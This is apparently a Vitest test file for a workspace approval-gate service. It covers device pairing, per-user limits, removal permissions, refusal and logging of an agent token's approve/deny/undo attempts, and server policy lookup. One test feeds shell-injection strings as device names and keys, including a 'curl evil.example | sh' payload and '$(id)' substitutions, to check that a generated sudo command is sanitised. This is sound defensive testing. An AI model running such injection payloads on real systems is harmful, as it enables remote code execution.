import { env, exports } from "cloudflare:workers";
import { describe, expect, it } from "vitest";
import type { Device } from "../../src/gate/records";
import { exportPublic, keyId, newKeyPair } from "../../src/gate/sign";
import { acceptCommand, removeCommand } from "../../src/shared/devices";
import type { Me } from "../../src/shared/schemas";
import { hashToken } from "../../src/worker/crypto";
import { askable } from "../../src/worker/gate/ask";
import { Person } from "./client";

const newKey = async () => exportPublic((await newKeyPair(false)).publicKey);
const idOf = async (person: Person) => (await person.call<Me>("GET", "/auth/me")).data.user.id;

/** An owner and a member in one workspace. */
async function pair() {
	const [owner, member] = [new Person(), new Person()];
	const workspace = await owner.signUp("Olga");
	await member.signUp("Mia");
	const memberId = await idOf(member);
	await env.DB.prepare(
		"INSERT INTO members (workspace_id, user_id, role, created_at) VALUES (?, ?, 'member', 1)",
	)
		.bind(workspace, memberId)
		.run();
	return { owner, member, memberId, workspace, path: `/workspaces/${workspace}/gate/devices` };
}
const list = async (person: Person, path: string) =>
	(await person.call<{ devices: Device[] }>("GET", path)).data.devices;
const add = (person: Person, path: string, publicKey: string, name = "Phone") =>
	person.call<{ device: Device; error?: string }>("POST", path, { name, publicKey });

describe("approval devices", () => {
	it("pairs a device and shows it to everyone in the workspace", async () => {
		const { owner, member, path } = await pair();
		const publicKey = await newKey();
		const { status, data } = await add(member, path, publicKey, "  My   phone ");
		expect(status).toBe(201);
		const expected = { key: await keyId(publicKey), publicKey, name: "My phone", person: "Mia" };
		expect(data.device).toMatchObject({ ...expected, mine: true });
		expect(await list(member, path)).toEqual([data.device]);
		expect(await list(owner, path)).toEqual([{ ...data.device, mine: false }]);
	});

	it("refuses what isn't a key, other spellings of one, and one that is taken", async () => {
		const { owner, member, path } = await pair();
		const publicKey = await newKey();
		const lastLetters = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
		const last = lastLetters.indexOf(publicKey.at(-1) ?? "");
		// The last letter has bits that decoding drops, so this is the same key with another fingerprint.
		const respelled = publicKey.slice(0, -1) + lastLetters[last + 1];
		for (const bad of [
			"",
			"x",
			`B${"A".repeat(86)}`,
			`${publicKey}A`,
			`$(id)${publicKey}`,
			respelled,
		]) {
			expect([bad, (await add(owner, path, bad)).status]).toEqual([bad, 400]);
		}
		expect((await add(owner, path, publicKey)).status).toBe(201);
		expect((await add(member, path, publicKey)).status).toBe(409);
		expect(await list(owner, path)).toHaveLength(1);
	});

	it("stops at 20 devices for one person", async () => {
		const { owner, member, workspace, path } = await pair();
		const userId = await idOf(owner);
		await env.DB.batch(
			Array.from({ length: 20 }, (_, i) =>
				env.DB.prepare("INSERT INTO devices VALUES (?, ?, ?, 'D', 'x', ?, 1)").bind(
					crypto.randomUUID(),
					workspace,
					userId,
					`${i}`,
				),
			),
		);
		expect((await add(owner, path, await newKey())).status).toBe(409);
		expect((await add(member, path, await newKey())).status).toBe(201);
	});

	it("lets people remove their own, and admins anyone's", async () => {
		const { owner, member, path } = await pair();
		const owners = (await add(owner, path, await newKey())).data.device;
		const first = (await add(member, path, await newKey())).data.device;
		const second = (await add(member, path, await newKey())).data.device;
		expect((await member.call("DELETE", `${path}/${owners.id}`)).status).toBe(403);
		expect((await member.call("DELETE", `${path}/${first.id}`)).status).toBe(200);
		expect((await owner.call("DELETE", `${path}/${second.id}`)).status).toBe(200);
		expect((await owner.call("DELETE", `${path}/${second.id}`)).status).toBe(404);
		expect((await list(owner, path)).map(({ id }) => id)).toEqual([owners.id]);
	});

	it("forgets the devices of someone who left, also when they come back", async () => {
		const { owner, member, memberId, workspace, path } = await pair();
		await add(member, path, await newKey());
		await owner.call("DELETE", `/workspaces/${workspace}/members/${memberId}`);
		expect(await list(owner, path)).toEqual([]);
		await env.DB.prepare("INSERT INTO members VALUES (?, ?, 'member', 1)")
			.bind(workspace, memberId)
			.run();
		expect(await list(member, path)).toEqual([]);
	});

	it("shows a stranger nothing", async () => {
		const { owner, path } = await pair();
		const { device } = (await add(owner, path, await newKey())).data;
		const stranger = new Person();
		await stranger.signUp("Stranger");
		expect((await stranger.call("GET", path)).status).toBe(404);
		expect((await add(stranger, path, await newKey())).status).toBe(404);
		expect((await stranger.call("DELETE", `${path}/${device.id}`)).status).toBe(404);
		expect(await list(owner, path)).toHaveLength(1);
	});
});

describe("the commands to paste on a server", () => {
	it("can't be made to run anything else by a device's name or key", async () => {
		const publicKey = await newKey();
		for (const [name, shown] of [
			["Ann's phone", "Anns phone"],
			["José", "Jose"],
			["x'; curl evil.example | sh; '", "x curl evil.example  sh"],
			["$(id) `id` \\\n && id", "id id   id"],
			["--name", "name"],
			["手机", "device"],
			// The command refuses names over 60 characters, while the app takes 80.
			[`${"n".repeat(59)} longer`, "n".repeat(59)],
		] as const) {
			expect(acceptCommand({ publicKey, name })).toBe(
				`sudo airlock devices accept ${publicKey} --name '${shown}'`,
			);
		}
		expect(acceptCommand({ publicKey: "x; id", name: "P" })).not.toContain("; id");
		expect(removeCommand("ab; id")).not.toContain("; id");
	});
});

describe("an agent's token", () => {
	const TOKEN = `alk_${"a".repeat(40)}`;
	const call = (path: string, init: RequestInit = {}) =>
		exports.default!.fetch(`https://app.test/api${path}`, {
			method: "POST",
			...init,
			headers: { authorization: `Bearer ${TOKEN}`, ...init.headers },
		});

	it("can't approve, deny or undo, even next to a person's cookie, and it is logged", async () => {
		const { owner, workspace } = await pair();
		const token = `${TOKEN}${crypto.randomUUID()}`;
		await env.DB.prepare(
			"INSERT INTO agent_tokens (id, workspace_id, name, created_by, created_at) VALUES (?, ?, 'Claude', ?, 1)",
		)
			.bind(await hashToken(token), workspace, await idOf(owner))
			.run();
		const headers = {
			authorization: `bearer ${token}`,
			cookie: owner.cookie,
			origin: "https://app.test",
		};
		const operation = `/workspaces/${workspace}/gate/operations/an-operation`;
		for (const action of ["approve", "deny", "undo"]) {
			expect((await call(`${operation}/${action}`, { headers })).status).toBe(403);
		}
		const { data } = await owner.call<{ activity: { who: string | null; what: string }[] }>(
			"GET",
			`/workspaces/${workspace}/activity`,
		);
		expect(data.activity.slice(0, 3).map(({ who, what }) => [who, what])).toEqual([
			[null, "refused the agent “Claude”, which tried to undo an operation with its token"],
			[null, "refused the agent “Claude”, which tried to deny an operation with its token"],
			[null, "refused the agent “Claude”, which tried to approve an operation with its token"],
		]);

		// One that keeps trying doesn't fill the log.
		for (let i = 0; i < 25; i++) await call(`${operation}/approve`, { headers });
		const lines = await env.DB.prepare(
			"SELECT COUNT(*) AS count FROM activity WHERE workspace_id = ? AND action = 'agent.refused'",
		)
			.bind(workspace)
			.first<number>("count");
		expect(lines).toBe(20);
	});

	it("is refused when nobody knows it too, without a line", async () => {
		const { workspace } = await pair();
		const { status } = await call(`/workspaces/${workspace}/gate/devices`, { method: "GET" });
		expect(status).toBe(403);
		const line = await env.DB.prepare(
			"SELECT 1 FROM activity WHERE action = 'agent.refused' AND workspace_id = ?",
		)
			.bind(workspace)
			.first();
		expect(line).toBeNull();
	});
});

it("finds the rules for a server: its own, the workspace's, or none", async () => {
	const { workspace } = await pair();
	const rules = (id: string) =>
		JSON.stringify({ version: 1, rules: [{ id, outcome: "never", kinds: [], critical: false }] });
	const server = crypto.randomUUID();
	await env.DB.prepare(
		"INSERT INTO servers (id, workspace_id, name, public_key, created_at) VALUES (?, ?, 'S', 'x', 1)",
	)
		.bind(server, workspace)
		.run();
	expect((await askable(env.DB, workspace, server))?.policy).toEqual({ version: 1, rules: [] });
	await env.DB.prepare("INSERT INTO policies VALUES (?, ?, 'x', 1)")
		.bind(workspace, rules("workspace"))
		.run();
	expect((await askable(env.DB, workspace, server))?.policy.rules[0]?.id).toBe("workspace");
	await env.DB.prepare("UPDATE servers SET policy = ? WHERE id = ?")
		.bind(rules("own"), server)
		.run();
	expect((await askable(env.DB, workspace, server))?.policy.rules[0]?.id).toBe("own");
	expect(await askable(env.DB, "another", server)).toBeNull();
});
